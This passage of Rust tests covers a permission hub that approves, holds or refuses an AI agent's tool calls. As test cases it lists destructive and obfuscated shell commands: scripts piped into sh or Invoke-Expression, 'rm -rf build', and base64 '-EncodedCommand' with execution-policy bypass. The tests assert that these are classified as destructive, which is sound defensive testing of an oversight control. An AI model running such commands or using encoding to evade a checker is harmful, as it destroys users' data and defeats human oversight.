            r"Write-Output $x | Invoke-Expression",
            r"Get-Content build.ps1 | iex",
            r"gc build.ps1 | Invoke-Expression",
            r"cat build.ps1 | iex",
            r"type build.ps1 | iex",
            r"Write-Output 'Remove-Item -Recurse build' | iex",
        ];
        for c in ps {
            assert_eq!(classify("PowerShell", &bash(c)), Class::Destructive, "{c}");
            skip_asks(&hub, &mut asks, "PowerShell", c).await;
        }
        // Controls: a pipe whose text is known and harmless, a literal that is not decoded, and a consumer that is not a
        // shell, run in Skip.
        for c in [
            r"printf 'ls\n' | sh",
            r"printf 'ls -la\npwd\n' | bash",
            r"printf '%s\n' 'ls -la' | sh",
            r"printf '%s\n' '\x72m -rf build' | sh",
            r"printf 'ls %s\n' build | sh",
            r"echo 'ls -la' | sh",
            r"echo -e 'ls\npwd' | sh",
            r"echo -E '\x72m -rf build' | sh",
            r"echo -eE '\x72m -rf build' | sh",
            r"echo -e 'ls' | sudo sh",
            r"printf 'echo \x72m\n' | sh",
            r"printf '\x72m -rf build' | grep foo",
            r"printf '%s' $X | wc -c",
            r"echo $X | grep foo",
            r"cat script.sh | grep rm",
            r"cat script.sh | wc -l",
            r"cat notes.txt | head -5",
            r"printf 'ls\n' | cat | sh",
            r"sh script.sh",
            r"sh -c 'ls' < script.sh",
            r"echo 'ls' | pwsh -c -",
        ] {
            assert_ne!(classify("Bash", &bash(c)), Class::Destructive, "{c}");
            assert_eq!(
                hub.request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
            assert_eq!(
                hub.harness_request("s", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
        }
        for c in [
            r"Write-Output 'Get-ChildItem' | iex",
            r"'Get-Date' | Invoke-Expression",
            r#"Get-Content build.ps1 | Select-String Remove"#,
        ] {
            assert_ne!(classify("PowerShell", &bash(c)), Class::Destructive, "{c}");
        }
        assert!(asks.try_recv().is_err(), "nothing else was asked");
    }

    /// ARCH G8: PowerShell's `-EncodedCommand` (base64 the check cannot read) stops in every spelling PowerShell takes,
    /// from either shell and behind `cmd /c`; the same shells running a readable command or a script file are judged by
    /// what they run.
    #[test]
    fn an_encoded_powershell_command_stops_in_every_spelling() {
        // "Get-Date" as UTF-16LE base64; what it says does not matter, the check cannot read it.
        let enc = "RwBlAHQALQBEAGEAdABlAA==";
        let flags = [
            "-EncodedCommand",
            "-encodedcommand",
            "-ENCODEDCOMMAND",
            "-EncodedC",
            "-enc",
            "-en",
            "-e",
            "-ec",
            "/EncodedCommand",
            "/enc",
        ];
        for tool in ["Bash", "PowerShell"] {
            for exe in ["powershell", "pwsh", "powershell.exe", "PWSH.EXE"] {
                for flag in flags {
                    for c in [
                        format!("{exe} {flag} {enc}"),
                        format!("{exe} -NoProfile -NonInteractive {flag} {enc}"),
                        format!("{exe} -ExecutionPolicy Bypass {flag} {enc}"),
                    ] {
                        assert_eq!(classify(tool, &bash(&c)), Class::Destructive, "{tool}: {c}");
                    }
                }
            }
        }
        assert_eq!(
            classify("Bash", &bash(&format!("cmd /c powershell -enc {enc}"))),
            Class::Destructive
        );
        for c in [
            "pwsh -NoProfile -Command Get-Date",
            "powershell -ExecutionPolicy Bypass -File build.ps1",
            "pwsh -ep Bypass -c Get-Date",
        ] {
            for tool in ["Bash", "PowerShell"] {
                assert_ne!(classify(tool, &bash(c)), Class::Destructive, "{tool}: {c}");
            }
        }
    }

    fn held_log(hub: &ApprovalHub) -> Arc<Mutex<Vec<HeldEvent>>> {
        let log = Arc::new(Mutex::new(Vec::new()));
        let l2 = log.clone();
        hub.on_held(move |e| l2.lock().unwrap().push(e.clone()));
        log
    }

    /// The harness's read-only views of the person's workspace are never refused, never asked about and never kept for a
    /// result card, in any mode and for every run class (a bot's declining run, a brief's hold, a routine, a chat).
    #[tokio::test]
    async fn the_workspace_read_tools_are_never_declined_in_any_run_class_or_mode() {
        let reads = [
            ("mcp__seq__chats", json!({"action": "list"})),
            ("mcp__seq__chats", json!({"action": "read", "chat_id": 4})),
            ("mcp__seq__workspace", json!({"action": "chats"})),
            (
                "mcp__seq__memory",
                json!({"action": "search", "query": "x"}),
            ),
            ("mcp__seq__memory_read", json!({"query": "x"})),
        ];
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        for mode in [Mode::Ask, Mode::Auto, Mode::Skip] {
            hub.set_run_declining("t5-bot", mode);
            hub.set_run_held_with_mode("t5-brief", 60_000, mode);
            hub.set_run_held("t5-night", 60_000);
            hub.set_run_mode("t5-chat", mode);
            for run in ["t5-bot", "t5-brief", "t5-night", "t5-chat"] {
                for (tool, input) in &reads {
                    let d = tokio::time::timeout(
                        std::time::Duration::from_secs(5),
                        hub.request(run, tool, input.clone()),
                    )
                    .await
                    .expect("a read never waits");
                    assert_eq!(d, Decision::Allow, "{mode:?} {run} {tool}");
                }
            }
        }
        assert!(asks.try_recv().is_err(), "nothing was asked");
        assert!(hub.take_declined(5).is_empty(), "no refusal for a card");
    }

    /// The read allow-list is by `(tool, action)`: a memory write or forget, a chat or workspace action that is not a view,
    /// and a call with no action are no read, so a run that refuses what it would ask refuses them (Ask and Auto; Skip is
    /// the person's own "ask nothing" and is not a run class here).
    #[tokio::test]
    async fn memory_and_workspace_writes_are_refused_in_every_run_class() {
        let writes = [
            (
                "mcp__seq__memory",
                json!({"action": "write", "key": "k", "body": "b"}),
            ),
            ("mcp__seq__memory", json!({"action": "forget", "key": "k"})),
            ("mcp__seq__memory", json!({"action": "add", "key": "k"})),
            ("mcp__seq__memory", json!({})),
            ("mcp__seq__memory_write", json!({"key": "k", "body": "b"})),
            ("mcp__seq__chats", json!({"action": "delete", "chat_id": 4})),
            ("mcp__seq__chats", json!({})),
            (
                "mcp__seq__workspace",
                json!({"action": "open", "chat_id": 4}),
            ),
            ("mcp__seq__workspace", json!({"action": "close"})),
            ("mcp__seq__workspace", json!({})),
        ];
        for (tool, input) in &writes {
            assert!(!is_private_read(tool, input), "{tool} {input}");
            assert_ne!(classify(tool, input), Class::Read, "{tool} {input}");
        }
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        for mode in [Mode::Ask, Mode::Auto] {
            hub.set_run_declining("t6-bot", mode);
            hub.set_run_held_with_mode("t6-brief", 20, mode);
            for run in ["t6-bot", "t6-brief"] {
                for (tool, input) in &writes {
                    let d = tokio::time::timeout(
                        std::time::Duration::from_secs(5),
                        hub.request(run, tool, input.clone()),
                    )
                    .await
                    .expect("a refusal never waits long");
                    assert_eq!(d, Decision::Deny, "{mode:?} {run} {tool} {input}");
                }
            }
        }
        while asks.try_recv().is_ok() {}
        // Skip (security review of ticket 134, attempt 2): a peer's run is refused the same, through the request and
        // through the harness's approve path, and nobody is asked. Ask and Auto leave a peer run's question to its card, so
        // only Skip is checked for it. The person's own bot and brief in Skip run them.
        hub.set_run_declining("t6-skip-bot", Mode::Skip);
        hub.set_run_held_with_mode("t6-skip-brief", 20, Mode::Skip);
        hub.set_run_peer("t6-skip-peer", Mode::Skip);
        for run in ["t6-skip-bot", "t6-skip-brief"] {
            for (tool, input) in &writes {
                let d = hub.harness_request(run, tool, input.clone()).await;
                assert_eq!(d, Decision::Allow, "skip harness {run} {tool} {input}");
            }
        }
        for run in ["t6-skip-peer"] {
            for (tool, input) in &writes {
                let d = tokio::time::timeout(
                    std::time::Duration::from_secs(5),
                    hub.harness_request(run, tool, input.clone()),
                )
                .await
                .expect("a refusal never waits long");
                assert_eq!(d, Decision::Deny, "skip harness {run} {tool} {input}");
                assert_eq!(
                    hub.request(run, tool, input.clone()).await,
                    Decision::Deny,
                    "skip request {run} {tool} {input}"
                );
            }
        }
        assert!(asks.try_recv().is_err(), "nobody was asked");
        // The person's own seat in Skip is unchanged: it asks nothing.
        hub.set_run_mode("t6-own", Mode::Skip);
        assert_eq!(
            hub.harness_request("t6-own", "mcp__seq__memory", json!({"action": "write"}))
                .await,
            Decision::Allow
        );
    }

    /// The permission ladder of a bot's run: nothing waits for an answer nobody gives. Read (Ask) refuses a write at once;
    /// the edit rung (Auto, with the run's folder) lets an edit inside it through and refuses a push, a delete and an edit
    /// outside, at once and for good. Each refusal is kept for the result card and no question reaches the person.
    #[tokio::test]
    async fn a_declining_run_refuses_at_once_what_it_would_ask_and_keeps_the_refusals() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        let log = held_log(&hub);
        let root = std::env::temp_dir().join("seq-ladder-root");
        std::fs::create_dir_all(&root).unwrap();
        let edit_in = json!({ "file_path": root.join("a.rs").to_string_lossy(), "content": "x" });
        let edit_out = json!({ "file_path": std::env::temp_dir().join("elsewhere.rs").to_string_lossy(), "content": "x" });
        // Rung 1: read. Reads run, every write is refused without waiting.
        hub.set_run_declining("t7-claude-1", Mode::Ask);
        hub.set_run_root("t7-claude-1", root.clone());
        assert!(hub.is_declining("t7-claude-1") && hub.is_unattended("t7-claude-1"));
        let tick = std::time::Duration::from_secs(5);
        let judged = |hub: Arc<ApprovalHub>,
                      run: &'static str,
                      tool: &'static str,
                      input: Value| async move {
            tokio::time::timeout(tick, async move { hub.request_why(run, tool, input).await })
                .await
                .expect("a declining run never waits")
        };
        let (d, told) = judged(hub.clone(), "t7-claude-1", "Edit", edit_in.clone()).await;
        // W3: a declining run's refusal names its never-asks limit.
        assert_eq!(
            (d, told),
            (
                Decision::Deny,
                Some(Refusal::ModeForbids(Forbidden::NeverAsks).message())
            )
        );
        assert_eq!(
            judged(
                hub.clone(),
                "t7-claude-1",
                "Read",
                json!({ "file_path": root.join("a.rs").to_string_lossy() })
            )
            .await
            .0,
            Decision::Allow
        );
        // Rung 2: edit. Inside its folder an edit runs; the floor stays.
        hub.set_run_declining("t7-claude-2", Mode::Auto);
        hub.set_run_root("t7-claude-2", root.clone());
        assert_eq!(
            judged(hub.clone(), "t7-claude-2", "Edit", edit_in).await.0,
            Decision::Allow
        );
        for (tool, input) in [
            ("Edit", edit_out),
            ("Bash", bash("git push origin HEAD")),
            ("Bash", bash("git push --force")),
            ("Bash", bash("rm -rf build")),
        ] {
            let (d, told) = judged(hub.clone(), "t7-claude-2", tool, input.clone()).await;
            // W3: a declining run's refusal names its never-asks limit.
            assert_eq!(
                (d, told),
                (
                    Decision::Deny,
                    Some(Refusal::ModeForbids(Forbidden::NeverAsks).message())
                ),
                "{tool} {input}"
            );
        }
        // Nothing was asked of the person and nothing was held: no card, no stored question, no pending id.
        assert!(asks.try_recv().is_err(), "no question reached the UI");
        assert!(
            log.lock().unwrap().is_empty(),
            "no held question was stored"
        );
        assert!(hub.pending_requests().is_empty());
        // The refusals are kept per thread, once.
        assert!(hub.take_declined(8).is_empty(), "another thread's card");
        let kept = hub.take_declined(7);
        assert_eq!(kept.len(), 5, "{kept:?}");
        assert!(kept[0].starts_with("Edit"), "{kept:?}");
        assert!(
            kept.iter().any(|l| l.contains("git push origin HEAD")),
            "{kept:?}"
        );
        assert!(hub.take_declined(7).is_empty(), "taken once");
        // A held run is not a declining one: its question still waits for the owner.
        hub.set_run_held("t9-claude-1", 60_000);
        assert!(hub.is_held("t9-claude-1") && !hub.is_declining("t9-claude-1"));
        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t9-claude-1", "Bash", bash("git push")).await });
        let q = asks.recv().await.unwrap();
        assert!(hub.respond(&q.id, Decision::Deny));
        assert_eq!(call.await.unwrap(), Decision::Deny);
    }

    /// A routine's question waits for the owner (wave 35): the owner's yes lets the call through, and the hook saw the
    /// question and its answer (what the store keeps so a restart still shows it).
    #[tokio::test]
    async fn a_held_runs_question_waits_for_the_owner_and_a_yes_lets_it_through() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        let log = held_log(&hub);
        hub.set_run_held("t5", 60_000);
        assert!(hub.is_unattended("t5") && hub.is_held("t5"));
        // The chat's mode switch never loosens it.
        hub.set_mode(Mode::Skip);
        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t5", "Bash", bash("cargo publish")).await });
        let q = asks.recv().await.unwrap();
        assert!(
            matches!(&log.lock().unwrap()[0], HeldEvent::Asked { request, deadline_ms } if request.id == q.id && *deadline_ms > 0)
        );
        assert!(hub.respond(&q.id, Decision::Allow));
        assert_eq!(call.await.unwrap(), Decision::Allow);
        assert!(
            matches!(&log.lock().unwrap()[1], HeldEvent::Resolved { id, decision: Decision::Allow, timed_out: false } if *id == q.id)
        );
    }

    /// A held run judged in Skip (a benchmark brief) runs an ordinary command without asking, and still holds a
    /// destructive one.
    #[tokio::test]
    async fn a_held_run_in_skip_mode_runs_a_destructive_call_unasked() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        hub.set_run_held_with_mode("t-skip", 60_000, Mode::Skip);
        assert!(hub.is_held("t-skip"));
        for c in ["npm test", "git push --force"] {
            assert_eq!(
                hub.request("t-skip", "Bash", bash(c)).await,
                Decision::Allow,
                "{c}"
            );
        }
        assert!(asks.try_recv().is_err());
    }

    #[tokio::test]
    async fn a_failed_held_question_save_can_deny_before_the_question_is_delivered() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_held("t-save", 60_000);
        let responder = hub.clone();
        hub.on_held(move |event| {
            if let HeldEvent::Asked { request, .. } = event {
                assert!(responder.respond(&request.id, Decision::Deny));
            }
        });
        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t-save", "Bash", bash("cargo publish")).await });
        let question = asks.recv().await.unwrap();
        assert!(!hub.respond(&question.id, Decision::Allow));
        assert_eq!(call.await.unwrap(), Decision::Deny);
    }

    #[tokio::test]
    async fn a_predeadline_answer_survives_a_slow_held_question_callback() {
        let (hub, _asks) = ApprovalHub::new(Mode::Auto);
        hub.set_run_held("t-slow-save", 300);
        let events = Arc::new(Mutex::new(Vec::new()));
        let event_log = events.clone();
        let (id_tx, id_rx) = std::sync::mpsc::channel::<String>();
        let (answer_tx, answer_rx) = std::sync::mpsc::channel();
        let answer_rx = Mutex::new(answer_rx);
        let responder = hub.clone();
        std::thread::spawn(move || {
            let id = id_rx.recv().unwrap();
            let accepted = responder.respond(&id, Decision::Allow);
            answer_tx.send(accepted).unwrap();
        });
        hub.on_held(move |event| {
            event_log.lock().unwrap().push(event.clone());
            if let HeldEvent::Asked { request, .. } = event {
                id_tx.send(request.id.clone()).unwrap();
                assert!(answer_rx
                    .lock()
                    .unwrap()
                    .recv_timeout(std::time::Duration::from_secs(1))
                    .unwrap());
                // The answer was accepted before expiry; persistence then stalls past it.
                std::thread::sleep(std::time::Duration::from_millis(350));
            }
        });

        assert_eq!(
            hub.request("t-slow-save", "Bash", bash("git push")).await,
            Decision::Allow
        );
        let id = match events.lock().unwrap().first() {
            Some(HeldEvent::Asked { request, .. }) => request.id.clone(),
            _ => panic!("held question was not recorded"),
        };
        assert!(!hub.respond(&id, Decision::Deny));
        assert!(matches!(
            events.lock().unwrap().last(),
            Some(HeldEvent::Resolved { id: resolved, decision: Decision::Allow, timed_out: false }) if resolved == &id
        ));
    }

    #[tokio::test]
    async fn a_held_runs_no_is_a_no_and_always_allow_never_becomes_a_rule() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let _log = held_log(&hub);
        hub.set_run_held("t6", 60_000);
        for (answer, want) in [
            (Decision::Deny, Decision::Deny),
            (Decision::AllowAlways, Decision::Allow),
        ] {
            let h2 = hub.clone();
            let call =
                tokio::spawn(async move { h2.request("t6", "Bash", bash("git push")).await });
            let q = asks.recv().await.unwrap();
            hub.respond(&q.id, answer);
            assert_eq!(call.await.unwrap(), want);
        }
        assert!(hub.always_rules().is_empty());
    }

    #[tokio::test]
    async fn a_held_question_nobody_answers_is_denied_when_its_hold_runs_out() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let log = held_log(&hub);
        hub.set_run_held("t7", 40);
        let d = hub.request("t7", "Bash", bash("git push")).await;
        assert_eq!(d, Decision::Deny);
        let q = asks.try_recv().unwrap();
        assert!(hub.pending_ids().is_empty(), "the expired question is gone");
        assert!(
            !hub.respond(&q.id, Decision::Allow),
            "a late answer changes nothing"
        );
        assert!(matches!(
            &log.lock().unwrap()[1],
            HeldEvent::Resolved {
                decision: Decision::Deny,
                timed_out: true,
                ..
            }
        ));
    }

    /// Move a paused clock forward and let every task that was waiting on it run to its next wait (a few turns of the one
    /// thread, no real time passes).
    async fn advance(ms: u64) {
        tokio::time::advance(std::time::Duration::from_millis(ms)).await;
        for _ in 0..4 {
            tokio::task::yield_now().await;
        }
    }

    // A paused clock: time moves only when the test advances it, so the 30 ms hold cannot expire early or be missed under load.
    #[tokio::test(start_paused = true)]
    async fn a_held_deadline_covers_a_full_chat_sink_and_rejects_late_answers() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let log = held_log(&hub);
        hub.set_run_held("t-full", 30);
        let (sink, mut chat) = mpsc::channel(1);
        sink.try_send(AgentEvent::ApprovalResolved {
            id: "occupy-sink".into(),
            decision: Decision::Deny,
        })
        .unwrap();
        hub.attach("t-full", sink);

        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t-full", "Bash", bash("git push")).await });
        tokio::task::yield_now().await;
        let id = hub.pending_ids().into_iter().next().unwrap();
        advance(60).await;

        assert!(
            !hub.respond(&id, Decision::Allow),
            "late answer must be refused"
        );
        assert!(hub.pending_ids().is_empty());
        assert!(hub.pending_requests().is_empty());
        assert!(hub.questions.lock().unwrap().is_empty());
        assert!(hub.waiting_for("t-full").is_none());
        assert_eq!(asks.try_recv().unwrap().id, id);
        assert!(matches!(
            log.lock().unwrap().last(),
            Some(HeldEvent::Resolved { id: resolved, decision: Decision::Deny, timed_out: true }) if resolved == &id
        ));
        assert!(matches!(
            chat.recv().await,
            Some(AgentEvent::ApprovalResolved { id: fake, .. }) if fake == "occupy-sink"
        ));
        assert!(matches!(
            chat.recv().await,
            Some(AgentEvent::ApprovalResolved { id: resolved, decision: Decision::Deny }) if resolved == id
        ));
        assert_eq!(call.await.unwrap(), Decision::Deny);
    }

    // Ticket 30: the hold ends at its deadline and not before, read off a clock the test moves (the old version slept 60 ms of
    // real time and depended on the machine keeping up). One millisecond short is still held; two past is denied.
    #[tokio::test(start_paused = true)]
    async fn a_held_question_stays_open_until_the_clock_reaches_its_deadline() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Auto);
        let log = held_log(&hub);
        hub.set_run_held("t-edge", 30);
        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t-edge", "Bash", bash("git push")).await });
        tokio::task::yield_now().await;
        let id = hub.pending_ids().into_iter().next().unwrap();
        assert_eq!(asks.try_recv().unwrap().id, id);

        advance(29).await;
        assert_eq!(
            hub.pending_ids(),
            vec![id.clone()],
            "29 ms into a 30 ms hold: still open"
        );
        assert!(!call.is_finished());

        advance(2).await;
        assert!(hub.pending_ids().is_empty(), "past the deadline: gone");
        assert!(
            !hub.respond(&id, Decision::Allow),
            "a late answer changes nothing"
        );
        assert_eq!(call.await.unwrap(), Decision::Deny);
        assert!(matches!(
            log.lock().unwrap().last(),
            Some(HeldEvent::Resolved { id: resolved, decision: Decision::Deny, timed_out: true }) if resolved == &id
        ));
    }

    #[tokio::test]
    async fn respond_after_deadline_is_denied_before_timeout_task_is_polled() {
        let (hub, _asks) = ApprovalHub::new(Mode::Auto);
        let log = held_log(&hub);
        hub.set_run_held("t-race", 20);
        let (sink, mut chat) = mpsc::channel(1);
        sink.try_send(AgentEvent::ApprovalResolved {
            id: "occupy-sink".into(),
            decision: Decision::Deny,
        })
        .unwrap();
        hub.attach("t-race", sink);

        let h2 = hub.clone();
        let call =
            tokio::spawn(async move { h2.request("t-race", "Bash", bash("git push")).await });
        tokio::task::yield_now().await;
        let id = hub.pending_ids().into_iter().next().unwrap();
        // Block this current-thread runtime so the deadline passes while the request task's
        // timeout future cannot be polled. respond() must enforce the stored deadline itself.
        std::thread::sleep(std::time::Duration::from_millis(40));
        assert!(!hub.respond(&id, Decision::Allow));
        tokio::task::yield_now().await;
        assert!(matches!(
            log.lock().unwrap().last(),
            Some(HeldEvent::Resolved { id: resolved, decision: Decision::Deny, timed_out: true }) if resolved == &id
        ));
        assert!(matches!(
            chat.recv().await,
            Some(AgentEvent::ApprovalResolved { id: fake, .. }) if fake == "occupy-sink"
        ));
        assert!(matches!(
            chat.recv().await,
            Some(AgentEvent::ApprovalResolved { id: resolved, decision: Decision::Deny }) if resolved == id
        ));
        assert_eq!(call.await.unwrap(), Decision::Deny);
        assert!(hub.pending_ids().is_empty());
        assert!(hub.pending_requests().is_empty());
        assert!(hub.waiting_for("t-race").is_none());
    }

    #[tokio::test]
    async fn an_answer_accepted_before_deadline_wins_while_chat_delivery_is_blocked() {
        let (hub, _asks) = ApprovalHub::new(Mode::Auto);
        let log = held_log(&hub);
        for (run_id, answer) in [
            ("t-full-allow", Some(Decision::Allow)),
            ("t-full-deny", Some(Decision::Deny)),
            ("t-full-detach", None),
        ] {
            hub.set_run_held(run_id, 10_000);
            let (sink, mut chat) = mpsc::channel(1);
            sink.try_send(AgentEvent::ApprovalResolved {
                id: "occupy-sink".into(),
                decision: Decision::Deny,
            })
            .unwrap();
            hub.attach(run_id, sink);
            let h2 = hub.clone();
            let run = run_id.to_string();
            let call =
                tokio::spawn(async move { h2.request(&run, "Bash", bash("git push")).await });
            tokio::task::yield_now().await;
            let id = hub.pending_ids().into_iter().next().unwrap();
            match answer {
                Some(decision) => assert!(hub.respond(&id, decision)),
                None => hub.detach(run_id),
            }
            tokio::task::yield_now().await;
            let want = answer.unwrap_or(Decision::Deny);
            assert!(matches!(
                log.lock().unwrap().last(),
                Some(HeldEvent::Resolved { id: resolved, decision, timed_out: false }) if resolved == &id && *decision == want
            ));
            assert!(matches!(
                chat.recv().await,
                Some(AgentEvent::ApprovalResolved { id: fake, .. }) if fake == "occupy-sink"
            ));
            assert!(matches!(
                chat.recv().await,
                Some(AgentEvent::ApprovalResolved { id: resolved, decision }) if resolved == id && decision == want
            ));
            assert_eq!(call.await.unwrap(), want);
        }
    }

    /// The hold never reaches computer use: an unattended run is denied without a question, held or not.
    #[tokio::test]
    async fn a_held_run_still_never_gets_computer_use_and_a_grant_is_for_one_call() {
        let (hub, mut asks) = ApprovalHub::new(Mode::Skip);
        let log = held_log(&hub);
        hub.set_run_held("t8", 60_000);
        assert_eq!(
            hub.harness_request("t8", CU, cu("click", "notepad.exe"))
                .await,
            Decision::Deny
        );
        assert!(asks.try_recv().is_err() && log.lock().unwrap().is_empty());
        // The owner's yes after a restart re-runs the routine with that one call granted, once.
        hub.grant_once("t8", rule_key("Bash", &bash("git push")));
        hub.grant_once("t8", rule_key(CU, &cu("click", "notepad.exe")));
        assert_eq!(
            hub.request("t8", "Bash", bash("git push")).await,
            Decision::Allow
        );
        assert_eq!(
            hub.harness_request("t8", CU, cu("click", "notepad.exe"))
                .await,
            Decision::Deny
        );
        let h2 = hub.clone();
        let again = tokio::spawn(async move { h2.request("t8", "Bash", bash("git push")).await });
        let q = asks.recv().await.unwrap();
        hub.respond(&q.id, Decision::Deny);
        assert_eq!(again.await.unwrap(), Decision::Deny);
    }

    /// Oct 26 stall: a sub-agent's question showed only in its side thread, so the person never saw it and the lead's
    /// `await` timed out. It now shows in the lead's chat as well (and the lead's lead), says what the run waits on, and
    /// an answer from there resolves it. A run with no lead posts to its own chat only.
    #[tokio::test]
    async fn a_sub_agents_question_shows_in_its_leads_chat() {
        let (hub, _asks) = ApprovalHub::new(Mode::Ask);
        hub.set_run_mode("lead", Mode::Ask);
        hub.inherit_run("lead", "child");
        hub.inherit_run("child", "grandchild");
        let (ltx, mut lead_chat) = mpsc::channel(8);
        let (ctx, mut child_chat) = mpsc::channel(8);
        hub.attach("lead", ltx);
        hub.attach("child", ctx);
        let h = hub.clone();
        let t = tokio::spawn(async move {
            h.request("grandchild", "Bash", json!({"command": "rm -rf build"}))
                .await
        });
        let AgentEvent::Approval { id, label, .. } = lead_chat.recv().await.unwrap() else {
            panic!("the lead's chat did not get the question")
        };
        assert!(matches!(
            child_chat.recv().await.unwrap(),
            AgentEvent::Approval { .. }
        ));
        assert_eq!(
            hub.waiting_for("grandchild").as_deref(),
            Some(label.as_str())
        );
        assert!(hub.waiting_for("lead").is_none());
        assert!(hub.respond(&id, Decision::Allow));
        assert_eq!(t.await.unwrap(), Decision::Allow);
        assert!(hub.waiting_for("grandchild").is_none());
        assert!(matches!(
            lead_chat.recv().await.unwrap(),
            AgentEvent::ApprovalResolved { .. }
        ));
        assert!(matches!(
            child_chat.recv().await.unwrap(),
            AgentEvent::ApprovalResolved { .. }
        ));
        // Negative control: the lead's own question is not echoed to anyone above it.
        let h = hub.clone();
        let t = tokio::spawn(
            async move { h.request("lead", "Bash", json!({"command": "rm x"})).await },
        );
        let AgentEvent::Approval { id, .. } = lead_chat.recv().await.unwrap() else {
            panic!()
        };
        assert!(child_chat.try_recv().is_err());
        hub.respond(&id, Decision::Deny);
        t.await.unwrap();
    }

    /// Whether a call of run "cap" asks the person (answered no here) instead of being decided on its own, through both
    /// doors (the agent CLI's check and the harness `approve` tool), which must agree.
    async fn asks_first(
        hub: &Arc<ApprovalHub>,
        asks: &mut mpsc::UnboundedReceiver<ApprovalRequest>,
        tool: &'static str,
        input: &Value,
    ) -> bool {
        let mut asked = vec![];
        for harness in [false, true] {
            let (h, i) = (hub.clone(), input.clone());
            let mut call = tokio::spawn(async move {
                if harness {
                    h.harness_request("cap", tool, i).await
                } else {
                    h.request("cap", tool, i).await
                }
            });
            tokio::select! {
                d = &mut call => {
                    assert_eq!(d.unwrap(), Decision::Allow, "{tool} {input}");
                    asked.push(false);
                }
                q = asks.recv() => {
                    assert!(hub.respond(&q.unwrap().id, Decision::Deny));
                    assert_eq!(call.await.unwrap(), Decision::Deny, "{tool} {input}");
                    asked.push(true);
                }
            }
        }
        assert_eq!(asked[0], asked[1], "both doors agree: {tool} {input}");
        asked[0]
    }

    /// Coding tasks route to coding threads wherever they start: a run that is not a coding
    /// thread is refused every call that changes files in every mode, Skip included, and told to delegate; it still
    /// reads, and the coding thread it starts is not held to it.
    #[tokio::test]
    async fn a_run_outside_a_coding_thread_is_refused_every_write_and_told_to_delegate() {
        let (_base, root) = work_folder("codes-elsewhere");
        let writes = [
            (
                "Edit",
                json!({"file_path": "src/a.rs", "old_string": "a", "new_string": "b"}),
            ),
            ("Write", json!({"file_path": "notes.md", "content": "x"})),
            ("MultiEdit", json!({"file_path": "src/a.rs", "edits": []})),
            ("Bash", bash("sed -i s/a/b/ src/a.rs")),
            ("Bash", bash("echo hi > notes.md")),
            ("PowerShell", bash("Set-Content -Path a.txt -Value x")),
        ];
        for mode in [Mode::Ask, Mode::Auto, Mode::Skip] {
            let (hub, _asks) = ApprovalHub::new(mode);
            hub.set_run_mode("pilot", mode);
            hub.set_run_root("pilot", root.clone());
            hub.set_run_codes_elsewhere("pilot");
            assert!(hub.run_codes_elsewhere("pilot"));
            for (tool, input) in &writes {
                let quick = std::time::Duration::from_secs(5);
                let refused =
                    tokio::time::timeout(quick, hub.request_why("pilot", tool, input.clone()))
                        .await
                        .unwrap_or_else(|_| {
                            panic!("{mode:?} {tool} {input} was not refused at once")
                        });
                assert_eq!(
                    refused,
                    (Decision::Deny, Some(CODES_ELSEWHERE.to_string())),
                    "{mode:?} {tool} {input}"
                );
            }
            if mode != Mode::Ask {
                for (tool, input) in [
                    ("Read", json!({"file_path": "src/a.rs"})),
                    ("Bash", bash("git log -3")),
                ] {
                    assert_eq!(
                        hub.request_why("pilot", tool, input.clone()).await.0,
                        Decision::Allow,
                        "{mode:?} {tool}"
                    );
                }
            }
            hub.inherit_run("pilot", "coding");
            assert!(
                !hub.run_codes_elsewhere("coding"),
                "the coding thread it starts keeps every tool"
            );
        }
    }

    /// Slice B (AGENT-SYSTEM 4.5): a read only Pilot's run is refused every edit tool and every shell command that can
    /// change a file, in every mode, Skip included, with the reason; reads, searches and the project's checks still run.
    #[tokio::test]
    async fn a_read_only_pilots_run_is_refused_every_write_in_every_mode_and_still_reads() {
        let (_base, root) = work_folder("read-only-pilot");
        let writes = [
            (
                "Edit",
                json!({"file_path": "src/a.rs", "old_string": "a", "new_string": "b"}),
            ),
            ("Write", json!({"file_path": "notes.md", "content": "x"})),
            ("MultiEdit", json!({"file_path": "src/a.rs", "edits": []})),
            (
                "NotebookEdit",
                json!({"notebook_path": "a.ipynb", "new_source": "x"}),
            ),
            ("Bash", bash("echo hi > notes.md")),
            ("Bash", bash("grep -n x src/a.rs | tee out.txt")),
            ("Bash", bash("sed -i s/a/b/ src/a.rs")),
            ("Bash", bash("cp src/a.rs src/b.rs")),
            ("Bash", bash("python fix.py")),
            ("Bash", bash("node -e 'require(1)'")),
            ("Bash", bash("mkdir build")),
            ("Bash", bash("rm notes.md")),
            ("PowerShell", bash("Set-Content -Path a.txt -Value x")),
        ];
        for mode in [Mode::Ask, Mode::Auto, Mode::Skip] {
            let (hub, mut asks) = ApprovalHub::new(mode);
            hub.set_run_mode("cap", mode);
            hub.set_run_root("cap", root.clone());
            hub.set_run_pilot("cap", true, &[]);
            for (tool, input) in &writes {
                let quick = std::time::Duration::from_secs(5);
                let refused =
                    tokio::time::timeout(quick, hub.request_why("cap", tool, input.clone()))
                        .await
                        .unwrap_or_else(|_| {
                            panic!("{mode:?} {tool} {input} was not refused at once")
                        });
                assert_eq!(
                    refused,
                    (Decision::Deny, Some(READ_ONLY_PILOT.to_string())),
                    "{mode:?} {tool} {input}"
                );
                assert_eq!(
                    hub.harness_request("cap", tool, input.clone()).await,
                    Decision::Deny
                );
            }
            let mut reads = vec![
                ("Read", json!({"file_path": "src/a.rs"})),
                ("Grep", json!({"pattern": "TODO"})),
                ("Glob", json!({"pattern": "src/*.rs"})),
            ];
            if mode != Mode::Ask {
